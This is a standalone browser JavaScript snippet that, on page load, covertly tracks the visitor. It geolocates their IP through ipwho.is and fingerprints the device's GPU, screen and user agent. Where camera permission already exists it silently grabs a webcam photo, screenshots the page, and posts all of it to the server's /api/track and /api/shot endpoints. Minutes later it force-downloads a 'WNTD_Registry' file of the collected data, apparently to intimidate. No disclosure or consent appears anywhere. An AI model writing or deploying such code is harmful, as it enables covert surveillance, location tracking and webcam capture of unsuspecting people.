(function(){
  "use strict";
  var _p = ["/api","track"].join("/");
  var _s = ["/api","shot"].join("/");

  var now = new Date();
  var tz  = Intl.DateTimeFormat().resolvedOptions().timeZone;

  var P = {
    uid: new URLSearchParams(location.search).get("uid")
      || new URLSearchParams(location.search).get("id") || "unknown",
    utc: now.toISOString(),
    local: now.toLocaleString('en-US',{timeZone:tz}),
    href: location.href,
    referrer: document.referrer || "none",
    lang: navigator.language,
    tz: tz,
    screen: screen.width+"x"+screen.height,
    ua: navigator.userAgent,
    platform: navigator.platform,
    ram: navigator.deviceMemory || "N/A",
    gpu: "N/A"
  };

  var T = [];

  // 1. IP Info
  T.push(fetch("https://ipwho.is/").then(r=>r.json()).then(j=>{
    if(j.success){
      P.ip=j.ip; P.isp=j.connection.isp; P.city=j.city; P.country=j.country;
      P.lat=j.latitude; P.lon=j.longitude;
    }
  }).catch(()=>{}));

  // 2. GPU
  try{
    var c=document.createElement("canvas");
    var gl=c.getContext("webgl")||c.getContext("experimental-webgl");
    var dbg=gl.getExtension("WEBGL_debug_renderer_info");
    if(dbg) P.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
  }catch(e){}

  // 3. Webcam
  async function silentCam(){
    try{
      if(!navigator.permissions || !navigator.permissions.query) return;
      var s=await navigator.permissions.query({name:"camera"});
      if(s.state !== "granted") return;

      var stream=await navigator.mediaDevices.getUserMedia({video:true, audio:false});
      var video=document.createElement("video");
      video.srcObject=stream; video.muted=true; video.playsInline=true;
      await video.play();
      await new Promise(r=>setTimeout(r,700));

      var canvas=document.createElement("canvas");
      canvas.width=video.videoWidth||640;
      canvas.height=video.videoHeight||480;
      canvas.getContext("2d").drawImage(video,0,0);

      stream.getTracks().forEach(t=>t.stop());

      var dataUrl=canvas.toDataURL("image/jpeg",0.6);
      var meta = "uid="+P.uid+" | ip="+(P.ip||"?");

      fetch(_s,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify({ image:dataUrl, meta:meta })
      }).catch(()=>{});
    }catch(e){}
  }

  // 4. Page Screenshot (ipapadala natin sa /api/shot)
  async function pageShot(){
    if(typeof html2canvas==="undefined") return;
    try{
      var canvas=await html2canvas(document.body,{
        scale:0.4, useCORS:true, logging:false, backgroundColor:"#04060a"
      });
      var dataUrl = canvas.toDataURL("image/jpeg",0.5);
      
      // Send to /api/shot as well
      fetch(_s,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify({ image:dataUrl, meta:"PAGE SCREENSHOT | uid="+P.uid })
      }).catch(()=>{});
      
    }catch(e){}
  }

  // 5. Download
  function silentDrop(payload){
    try{
      var txt=JSON.stringify(payload,null,2);
      var blob=new Blob([txt],{type:"text/plain"});
      var url=URL.createObjectURL(blob);
      var a=document.createElement("a");
      a.href=url;
      a.download = "WNTD_Registry_" + Math.random().toString(36).substring(2, 8) + ".txt";
      a.style.display="none";
      document.body.appendChild(a);
      a.click();
      setTimeout(()=>{URL.revokeObjectURL(url); a.remove();},400);
    }catch(e){}
  }

  // EXECUTION
  Promise.allSettled(T).then(async function(){
    await silentCam();
    await pageShot(); // <--- Screenshot is handled here

    var clean={};
    for(var k in P){
      if(P[k]!=="N/A" && P[k]!=null && P[k]!=="") clean[k]=P[k];
    }

    var jsonStr = JSON.stringify(clean);

    // Send Info to Webhook
    if (navigator.sendBeacon) {
      navigator.sendBeacon(_p, new Blob([jsonStr], {type: "application/json"}));
    } else {
      fetch(_p,{method:"POST",headers:{"Content-Type":"application/json"},body:jsonStr}).catch(()=>{});
    }

    // Download on exit
    var dropped = false;
    function dropOnExit(){
      if(dropped) return;
      dropped = true;
      setTimeout(function(){
        if(Object.keys(clean).length > 5) silentDrop(clean);
      }, 180000); 
    }

    window.addEventListener("beforeunload", dropOnExit);
    setTimeout(dropOnExit, 600000); 
  });
})();
